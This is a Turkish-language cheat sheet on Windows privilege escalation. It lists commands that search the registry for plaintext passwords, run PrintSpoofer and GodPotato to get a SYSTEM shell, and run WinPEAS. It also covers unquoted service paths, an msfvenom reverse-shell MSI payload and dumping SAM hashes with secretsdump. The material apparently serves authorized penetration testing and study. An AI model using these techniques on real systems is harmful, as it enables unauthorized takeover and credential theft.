# 🪟 Windows Yetki Yükseltme (Privilege Escalation)

**Amaç:** Standart bir Windows kullanıcısından yerel yönetici (`Administrator`) veya en üst yetki olan `NT AUTHORITY\SYSTEM` seviyesine yükselmek.

---

## 1. İlk Kontrol Listesi (Manuel Keşif)

```cmd
# 1. Mevcut kullanıcının yetkilerini ve ayrıcalıklarını (Privileges) görme
whoami /priv

# 2. Sistem bilgisi, mimari ve yüklü güvenlik yamalarını (Hotfix) kontrol etme
systeminfo

# 3. Kayıt defterinde (Registry) düz metin parola arama
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

# 4. Arka planda çalışan servisleri listeleme
wmic service get name,displayname,pathname,startmode
```

---

## 2. Token Impersonation (`SeImpersonatePrivilege`)

`whoami /priv` çıktısında **`SeImpersonatePrivilege`** veya **`SeAssignPrimaryTokenPrivilege`** değerini **`Enabled`** olarak görüyorsan (genellikle IIS, MSSQL veya servis hesaplarında aktiftir), Potato saldırılarıyla doğrudan `SYSTEM` olabilirsin:

```cmd
# PrintSpoofer ile SYSTEM kabuğu alma
PrintSpoofer64.exe -i -c cmd.exe

# GodPotato ile komut çalıştırma
GodPotato-NET4.exe -cmd "cmd /c whoami"
```

---

## 3. Otomatik Tarama Aracı (WinPEAS)

Windows sistemindeki tüm yanlış yapılandırmaları, zayıf servis izinlerini ve unutulmuş parolaları analiz eder:

```cmd
winPEASx64.exe
```

---

## 4. Yaygın Windows PrivEsc Senaryoları

* **Unquoted Service Paths (Tırnaksız Servis Yolları):** Yolu boşluk içeren (`C:\Program Files\Ozel Servis\servis.exe`) ve tırnak içine alınmamış bir servis varsa ve ara dizinlere yazma yetkimiz bulunuyorsa, araya kendi `Ozel.exe` payload'ımızı koyarak servis yeniden başladığında `SYSTEM` yetkisi alırız.
* **AlwaysInstallElevated:** Kayıt defterinde bu ayar aktifse, standart bir kullanıcı bile `.msi` kurulum paketlerini `SYSTEM` yetkisiyle çalıştırabilir (`msfvenom -p windows/x64/shell_reverse_tcp ... -f msi`).
* **SAM & SYSTEM Yedekleri:** `C:\Windows\Repair` veya `C:\Windows\System32\config\RegBack` klasörlerinde unutulmuş yedek dosyaları varsa indirilip `samdump2` veya `secretsdump.py` ile yerel yönetici hash'leri çıkarılır.